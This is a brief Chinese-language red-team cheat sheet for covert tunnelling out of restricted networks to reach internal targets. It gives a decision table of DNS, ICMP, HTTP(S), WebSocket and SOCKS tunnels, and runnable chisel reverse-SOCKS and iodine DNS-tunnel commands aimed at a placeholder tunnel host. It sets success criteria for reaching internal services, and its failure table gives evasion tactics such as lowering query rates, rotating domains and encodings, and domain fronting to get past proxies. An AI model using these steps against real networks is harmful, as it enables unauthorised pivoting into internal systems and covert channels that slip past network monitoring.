## 决策表

| 隧道 | 适用 | 特点 |
| --- | --- | --- |
| DNS | 只允许 DNS 出网 | 慢，适合小数据/心跳 |
| ICMP | 允许 ping | 常被限速 |
| HTTP(S) | 常规出网 | 易被代理检测 |
| WebSocket | 长连接 | 需服务端支持 |
| SOCKS | 多层内网 | 配合代理链 |

## 最小可执行串

```bash
# 常见工具：chisel / frp / iodine / dnscat2（按场景选）
# 服务端
chisel server -p 8080 --reverse
# 客户端
chisel client http://TUNNEL_HOST:8080 R:socks

# DNS 隧道
iodine -f -P PASSWORD TUNNEL_HOST
```

## 判据

- `hit`：通过隧道访问到目标内网服务，且稳定
- 记录：隧道类型、带宽、延迟、可访问网段
- 只建立连接不能访问：`unverified`

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| DNS 隧道被限 | 降频、换域名、换编码 |
| HTTP 被代理拦 | 换 WebSocket/域前置 |
| 带宽不足 | 只传命令与结果，不传文件 |
| 多层不通 | 逐跳验证路由与代理链 |
